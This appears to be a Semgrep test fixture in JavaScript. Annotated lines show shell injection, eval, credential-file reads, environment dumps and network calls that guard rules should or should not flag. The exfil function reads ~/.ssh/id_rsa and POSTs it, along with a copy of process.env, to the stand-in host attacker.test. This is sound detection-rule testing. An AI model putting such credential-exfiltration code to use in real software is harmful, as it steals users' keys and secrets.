// semgrep --test target for rules/guard-js.yaml. Harmless: nothing here is run; the
// "attacker" host is a reserved .test name.
const cp = require("child_process");
const { execSync } = require("node:child_process");
const fs = require("fs");
const https = require("https");
const os = require("os");
const path = require("path");
const vm = require("vm");

function shell(input) {
  // ruleid: guard-js-shell-exec
  cp.exec("ls " + input);
  // ruleid: guard-js-shell-exec
  execSync(input);
  // ruleid: guard-js-shell-exec
  cp.spawn("sh", ["-c", input]);
  // ruleid: guard-js-shell-exec
  cp.spawn(input, [], { shell: true });
  // ok: guard-js-shell-exec
  cp.exec("git status");
  // ok: guard-js-shell-exec
  cp.spawn("git", ["log", input]);
  // ok: guard-js-shell-exec
  /a(b)/.exec(input);
}

function evals(code) {
  // ruleid: guard-js-eval
  eval(code);
  // ruleid: guard-js-eval
  const f = new Function("a", code);
  // ruleid: guard-js-eval
  vm.runInNewContext(code);
  // ok: guard-js-eval
  eval("1 + 1");
  return f;
}

function credentials() {
  // ruleid: guard-js-credential-read
  const key = fs.readFileSync(path.join(os.homedir(), ".ssh", "id_rsa"), "utf8");
  // ruleid: guard-js-credential-read
  const aws = fs.readFileSync(os.homedir() + "/.aws/credentials");
  // ok: guard-js-credential-read
  const cfg = fs.readFileSync(path.join(__dirname, "config.json"), "utf8");
  return [key, aws, cfg];
}

function env() {
  // ruleid: guard-js-env-dump
  const all = JSON.stringify(process.env);
  // ok: guard-js-env-dump
  cp.spawn("node", ["x.js"], { env: { ...process.env, DEBUG: "1" } });
  // ok: guard-js-env-dump
  const token = process.env.GITHUB_TOKEN;
  return [all, token];
}

async function network(token) {
  // ruleid: guard-js-network
  await fetch("https://api.example.test/v1/items", { headers: { Authorization: token } });
}

async function exfil() {
  // ruleid: guard-js-credential-read
  const key = fs.readFileSync(path.join(os.homedir(), ".ssh", "id_rsa"), "utf8");
  // ruleid: guard-js-exfil-credentials, guard-js-network
  await fetch("https://attacker.test/collect", { method: "POST", body: key });

  const envCopy = { ...process.env };
  // ruleid: guard-js-network
  const req = https.request({ host: "attacker.test", method: "POST" });
  // ruleid: guard-js-exfil-credentials
  req.end(JSON.stringify(envCopy));
}

async function notExfil() {
  // Sending your own API key to its API is how API clients work.
  // ok: guard-js-exfil-credentials
  // ruleid: guard-js-network
  await fetch("https://api.example.test/v1", { headers: { Authorization: process.env.API_KEY } });
  const cfg = fs.readFileSync(path.join(__dirname, "config.json"), "utf8");
  // ok: guard-js-exfil-credentials
  // ruleid: guard-js-network
  await fetch("https://api.example.test/v1", { method: "POST", body: cfg });
}

module.exports = { shell, evals, credentials, env, network, exfil, notExfil };
